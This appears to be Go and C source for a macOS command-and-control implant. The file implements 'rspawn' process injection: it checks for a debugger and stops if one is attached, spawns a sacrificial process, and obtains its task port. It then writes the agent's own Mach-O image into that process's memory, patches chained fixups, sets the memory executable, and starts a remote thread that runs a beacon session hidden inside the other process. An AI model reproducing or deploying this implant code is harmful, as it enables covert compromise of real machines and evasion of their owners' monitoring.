//go:build darwin
// +build darwin

package implant

/*
#cgo LDFLAGS: -framework Foundation

#include <mach/mach.h>
#include <mach/mach_vm.h>
#include <pthread.h>
#include <sys/sysctl.h>
#include <unistd.h>
#include <dlfcn.h>
#include <stdlib.h>

static void *spawn_dlsym(const char *name) {
    return dlsym(RTLD_DEFAULT, name);
}

// ---- task port --------------------------------------------------------
static kern_return_t bof_task_for_pid(int pid, mach_port_t *task) {
    return task_for_pid(mach_task_self(), pid, task);
}

// ---- remote memory operations ------------------------------------------
static kern_return_t bof_remote_alloc(mach_port_t task,
    uint64_t *addr, uint64_t size) {
    return mach_vm_allocate(task, (mach_vm_address_t *)addr,
        (mach_vm_size_t)size, VM_FLAGS_ANYWHERE);
}

static kern_return_t bof_remote_write(mach_port_t task,
    uint64_t addr, const void *data, uint64_t len) {
    return mach_vm_write(task, (mach_vm_address_t)addr,
        (vm_offset_t)data, (mach_msg_type_number_t)len);
}

static kern_return_t bof_remote_protect(mach_port_t task,
    uint64_t addr, uint64_t size, int prot) {
    return mach_vm_protect(task, (mach_vm_address_t)addr,
        (mach_vm_size_t)size, FALSE, (int)prot);
}

// ---- remote thread ------------------------------------------------------
#ifdef __arm64__
#include <mach/arm/thread_status.h>
static kern_return_t bof_remote_thread(mach_port_t task,
    uint64_t entry, uint64_t sp, thread_t *thread) {
    arm_thread_state64_t state;
    memset(&state, 0, sizeof(state));
    state.__pc = entry;
    state.__lr = entry;  // loop back if agent returns
    state.__sp = sp;
    state.__fp = sp;
    return thread_create_running(task, ARM_THREAD_STATE64,
        (thread_state_t)&state, ARM_THREAD_STATE64_COUNT, thread);
}
#else
#include <mach/i386/thread_status.h>
static kern_return_t bof_remote_thread(mach_port_t task,
    uint64_t entry, uint64_t sp, thread_t *thread) {
    x86_thread_state64_t state;
    memset(&state, 0, sizeof(state));
    state.__rip = entry;
    state.__rsp = sp;
    return thread_create_running(task, x86_THREAD_STATE64,
        (thread_state_t)&state, x86_THREAD_STATE64_COUNT, thread);
}
#endif

// ---- stack allocation for the remote thread -----------------------------
static kern_return_t bof_remote_stack(mach_port_t task,
    uint64_t *stack, uint64_t size) {
    *stack = 0;
    kern_return_t kr = mach_vm_allocate(task,
        (mach_vm_address_t *)stack, (mach_vm_size_t)size, VM_FLAGS_ANYWHERE);
    if (kr != KERN_SUCCESS) return kr;
    // write a small canary at the stack top so we know it's mapped
    uint64_t zero = 0;
    kr = mach_vm_write(task, (mach_vm_address_t)(*stack + size - 16),
        (vm_offset_t)&zero, 8);
    return kr;
}

static int check_debugger_pid(void) {
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_PID, getpid()};
    struct kinfo_proc info;
    size_t size = sizeof(info);
    if (sysctl(mib, 4, &info, &size, NULL, 0) == 0) {
        return (info.kp_proc.p_flag & P_TRACED) != 0;
    }
    return 0;
}
*/
import "C"

import (
	"bytes"
	"debug/macho"
	"encoding/binary"
	"fmt"
	"os"
	"os/exec"
	"time"
	"unsafe"
)

// rspawnInjectReal spawns the configured process (e.g., /bin/sleep),
// loads the agent binary into its memory, and starts a new beacon
// session inside that process.
func rspawnInjectReal(a *agent) (string, error) {
	if a == nil {
		return "", fmt.Errorf("rspawn: agent state unavailable")
	}
	if C.check_debugger_pid() == 1 {
		return "", fmt.Errorf("rspawn: debugger detected")
	}

	a.mu.Lock()
	cmdline := append([]string(nil), a.rspawnTo...)
	a.mu.Unlock()

	if len(cmdline) == 0 {
		return "", fmt.Errorf("rspawn: no spawn target set; use rspawnto set <path> [args...]")
	}

	// ---- 1. read our own binary ----
	selfPath, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("rspawn: resolve agent binary: %w", err)
	}
	binaryData, err := os.ReadFile(selfPath)
	if err != nil {
		return "", fmt.Errorf("rspawn: read agent binary: %w", err)
	}

	// ---- 2. spawn the real sacrificial process ----
	cmd := exec.Command(cmdline[0], cmdline[1:]...)
	if err := cmd.Start(); err != nil {
		return "", fmt.Errorf("rspawn: spawn %s: %w", cmdline[0], err)
	}
	pid := cmd.Process.Pid

	go func() { _ = cmd.Wait() }()


	// ---- 3. get the task port ----
	var task C.mach_port_t
	kr := C.bof_task_for_pid(C.int(pid), &task)
	if kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rspawn: task_for_pid failed (kr=%d): needs same-uid or root, target must not be hardened", kr)
	}

	// ---- 4. parse the agent Mach-O ----
	f, err := macho.NewFile(bytes.NewReader(binaryData))
	if err != nil {
		return "", fmt.Errorf("rspawn: parse agent binary: %w", err)
	}

	// image layout (same logic as executeMachOExecutableInMemory)
	segs := segmentsOf(f)
	minVM := uint64(1) << 62
	maxVM := uint64(0)
	for _, s := range segs {
		if s.Name == "__PAGEZERO" || s.Memsz == 0 {
			continue
		}
		if s.Addr < minVM {
			minVM = s.Addr
		}
		if end := s.Addr + s.Memsz; end > maxVM {
			maxVM = end
		}
	}
	if maxVM <= minVM {
		return "", fmt.Errorf("rspawn: agent has no loadable segments")
	}
	slide := minVM
	imageSize := (maxVM - minVM + 0x3FFF) &^ 0x3FFF

	// ---- 5. allocate image + stack in the remote process ----
	var remoteBase C.uint64_t
	kr = C.bof_remote_alloc(task, &remoteBase, C.uint64_t(imageSize))
	if kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rspawn: remote alloc image (kr=%d)", kr)
	}

	var remoteStack C.uint64_t
	kr = C.bof_remote_stack(task, &remoteStack, C.uint64_t(512*1024)) // 512KB stack
	if kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rspawn: remote alloc stack (kr=%d)", kr)
	}
	stackTop := uint64(remoteStack) + 512*1024 - 0x100 // leave guard at the bottom

	// ---- 6. copy segments into the remote process ----
	for _, s := range segs {
		if s.Filesz == 0 || s.Name == "__PAGEZERO" {
			continue
		}
		if int(s.Offset+s.Filesz) > len(binaryData) {
			return "", fmt.Errorf("rspawn: segment %s exceeds file", s.Name)
		}
		segData := binaryData[s.Offset : s.Offset+s.Filesz]
		remoteAddr := uint64(remoteBase) + (s.Addr - slide)
		kr = C.bof_remote_write(task, C.uint64_t(remoteAddr), unsafe.Pointer(&segData[0]), C.uint64_t(len(segData)))
		if kr != C.KERN_SUCCESS {
			return "", fmt.Errorf("rspawn: write segment %s (kr=%d)", s.Name, kr)
		}
	}

	// ---- 7. apply chained fixups for the remote base ----
	if err := applyChainedFixupsRemote(f, binaryData, task, uint64(remoteBase), slide); err != nil {
		return "", fmt.Errorf("rspawn: fixups: %w", err)
	}

	// ---- 8. find entry point and protect segments ----
	entryOff, err := findMainEntryOffset(binaryData)
	if err != nil {
		return "", err
	}
	entryAddr := uint64(remoteBase) + entryOff

	for _, s := range segs {
		if s.Prot&0x4 == 0 {
			continue
		}
		remoteAddr := uint64(remoteBase) + (s.Addr - slide)
		sz := (s.Memsz + 0x3FFF) &^ 0x3FFF
		kr = C.bof_remote_protect(task, C.uint64_t(remoteAddr), C.uint64_t(sz), 5) // PROT_READ|PROT_EXEC
		if kr != C.KERN_SUCCESS {
			return "", fmt.Errorf("rspawn: protect %s (kr=%d)", s.Name, kr)
		}
	}

	// ---- 9. create the thread ----
	var thread C.thread_t
	kr = C.bof_remote_thread(task, C.uint64_t(entryAddr), C.uint64_t(stackTop), &thread)
	if kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rspawn: thread_create_running (kr=%d)", kr)
	}

	// track the spawned process
	state := &rspawnState{
		cmdline: cmdline,
		pid:     pid,
		started: time.Now(),
		proc:    cmd.Process,
	}
	a.mu.Lock()
	a.rspawn = state
	a.mu.Unlock()

	return "", nil
}

// applyChainedFixupsRemote applies rebase + bind fixups using remote
// memory writes (same parsing as applyChainedFixups, different write path).
func applyChainedFixupsRemote(f *macho.File, data []byte, task C.mach_port_t, base, slide uint64) error {
	blob, err := findChainedFixupsBlob(data)
	if err != nil {
		return err
	}
	le := binary.LittleEndian

	if le.Uint16(blob[0:2]) != 0 {
		return fmt.Errorf("unsupported fixups version %d", le.Uint16(blob[0:2]))
	}
	startsOffset := le.Uint32(blob[4:8])
	importsOffset := le.Uint32(blob[8:12])
	symbolsOffset := le.Uint32(blob[12:16])
	importsCount := le.Uint32(blob[16:20])
	importsFormat := le.Uint32(blob[20:24])

	// parse + resolve imports (same as local version)
	type imp struct {
		name   string
		addend int64
	}
	imports := make([]imp, importsCount)
	symPool := blob[symbolsOffset:]
	for i := uint32(0); i < importsCount; i++ {
		var v uint32
		var addend int64
		switch importsFormat {
		case dyldChainImport:
			v = le.Uint32(blob[importsOffset+i*4:])
		case dyldChainImportAddend:
			v = le.Uint32(blob[importsOffset+i*8:])
			addend = int64(int32(le.Uint32(blob[importsOffset+i*8+4:])))
		default:
			return fmt.Errorf("imports format %d unsupported", importsFormat)
		}
		nameOff := v >> 9
		if int(nameOff) < len(symPool) {
			if end := bytes.IndexByte(symPool[nameOff:], 0); end > 0 {
				imports[i].name = string(symPool[nameOff : nameOff+uint32(end)])
			}
		}
		imports[i].addend = addend
	}

	importAddr := make([]uint64, len(imports))
	for i, im := range imports {
		if im.name == "" {
			return fmt.Errorf("import %d empty name", i)
		}
		name := im.name
		if name[0] != '_' {
			name = "_" + name
		}
		cn := C.CString(name)
		p := C.spawn_dlsym(cn)
		C.free(unsafe.Pointer(cn))
		if p == nil {
			return fmt.Errorf("unresolved import %q", im.name)
		}
		importAddr[i] = uint64(uintptr(p)) + uint64(im.addend)
	}

	// walk chains and apply fixups via remote writes
	segCount := le.Uint32(blob[startsOffset:])
	segs := segmentsOf(f)
	for segIdx, s := range segs {
		if uint32(segIdx) >= segCount {
			break
		}
		info := le.Uint32(blob[startsOffset+4+uint32(segIdx)*4:])
		if info == 0 {
			continue
		}
		ss := blob[startsOffset+info:]
		pageSize := uint64(le.Uint16(ss[4:6]))
		pointerFormat := le.Uint16(ss[6:8])
		pageCount := le.Uint16(ss[20:22])
		if pointerFormat != 2 && pointerFormat != 6 {
			return fmt.Errorf("pointer format %d unsupported", pointerFormat)
		}

		for p := uint32(0); p < uint32(pageCount); p++ {
			start := le.Uint16(ss[22+p*2:])
			if start == 0xFFFF {
				continue
			}
			pageVM := s.Addr + uint64(p)*pageSize
			off := uint64(start)
			for {
				// read the entry from the local copy (pre-fixup)
				localOff := pageVM - slide + off
				entry := le.Uint64(data[localOff+0:]) // segments were copied from file offsets
				next := (entry >> 51) & 0xFFF

				// compute the fixup value
				var newVal uint64
				if entry&(1<<63) != 0 { // bind
					ord := entry & 0xFFFFFF
					add := int64((entry >> 24) & 0xFF)
					if add >= 128 {
						add -= 256
					}
					if ord < uint64(len(importAddr)) {
						newVal = importAddr[ord] + uint64(add)
					}
				} else { // rebase
					target := entry & 0xFFFFFFFFF
					newVal = base + target
				}

				// write the fixup to the remote process
				remoteAddr := base + (pageVM - slide) + off
				kr := C.bof_remote_write(task, C.uint64_t(remoteAddr),
					unsafe.Pointer(&newVal), C.uint64_t(8))
				if kr != C.KERN_SUCCESS {
					continue // skip failed writes, keep going
				}

				if next == 0 || off+next*4+8 > pageSize {
					break
				}
				off += next * 4
			}
		}
	}
	return nil
}
